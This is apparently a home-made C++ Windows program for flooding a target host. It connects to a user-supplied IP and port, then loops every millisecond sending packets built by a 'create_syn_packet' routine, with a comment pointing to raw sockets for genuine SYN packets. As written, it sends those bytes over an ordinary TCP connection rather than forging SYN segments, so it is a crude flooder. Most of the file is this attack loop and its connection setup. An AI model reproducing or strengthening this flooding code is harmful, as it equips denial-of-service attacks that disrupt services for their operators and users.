#include "sender.h"
#include "packet.h"
#include <iostream>
#include <thread>
#include <atomic>
#include <stdexcept>
#include <cstring>
#include <WinSock2.h>
#include <WS2tcpip.h>
#include <regex>

#pragma comment(lib, "ws2_32.lib")

Sender::Sender(const string& ip, int port)
	: target_ip(ip), target_port(port), is_connected(false) {
	WSADATA wsaData;
	if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
		throw runtime_error("WSAStartup epic fail!");
	}
	//for real raw tcp syn packets use SOCK_RAW and IPPROTO_TCP
	sock = socket(AF_INET, SOCK_STREAM, 0);
	if (sock == INVALID_SOCKET) {
		cleanup();
		throw runtime_error("Error creating socket");
	}
	connect_to_target();

}
Sender::~Sender() {
	cleanup();
}
string trim(const string& str) {
	size_t first = str.find_first_not_of(" \t\r\n");
	size_t last = str.find_last_not_of(" \t\r\n");
	return (first == string::npos) ? "" : str.substr(first, (last - first + 1));
}
bool is_valid_ip(const string& ip) {
	regex ip_regex("^(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)$");
	return regex_match(ip, ip_regex);
}
void Sender::connect_to_target() {
	string trimmed_ip = trim(target_ip);
	if (!is_valid_ip(trimmed_ip)) {
		cerr << "invalid IP address (failed ip regex): " << trimmed_ip << endl;
		throw runtime_error("Invalid IP address format (failed ip regex)");
	}
	sockaddr_in serverAddr;
	serverAddr.sin_family = AF_INET;
	serverAddr.sin_port = htons(target_port);
	wstring wide_target_ip(trimmed_ip.begin(), trimmed_ip.end());
	wcout << wide_target_ip << endl;
	int result = InetPton(AF_INET, wide_target_ip.c_str(), &serverAddr.sin_addr);
	if (result != 1) {
		int error_code = WSAGetLastError();
		cleanup();
		cerr << "InetPtonW failed with error code: " << error_code << endl;
		throw runtime_error("Invalid ip address (InetPtonW failed)");
	}
	result = connect(sock, (struct sockaddr*)&serverAddr, sizeof(serverAddr));
	if (result < 0){
		int error_code = WSAGetLastError();
		cerr << "Failed to connect, ERROR CODE: " << error_code << endl;
		cleanup();
		throw runtime_error("failed to connect");
	}
	is_connected = true;
	cout << "Connected to " << target_ip << ":" << target_port << endl;
}
void Sender::send_packets() {
	if (!is_connected) {
		cerr << "Not Connected" << endl;
		return;
	}
	int i = 1;
	while (is_sending) {
		Packet packet = Packet::create_syn_packet();
		char buffer[4096];
		size_t packet_size = packet.serialize(buffer);
		int bytes_sent = send(sock, buffer, packet_size, 0);
		if (bytes_sent == SOCKET_ERROR) {
			cerr << "Error sending packet" << endl;
			break;
		}
		cout << "packet #" << i << " sent \r";
		this_thread::sleep_for(chrono::milliseconds(1));
		i++;
	}
	cleanup();
}
void Sender::cleanup() {
	if (is_connected) {
		closesocket(sock);
		is_connected = false;
	}
	WSACleanup();
}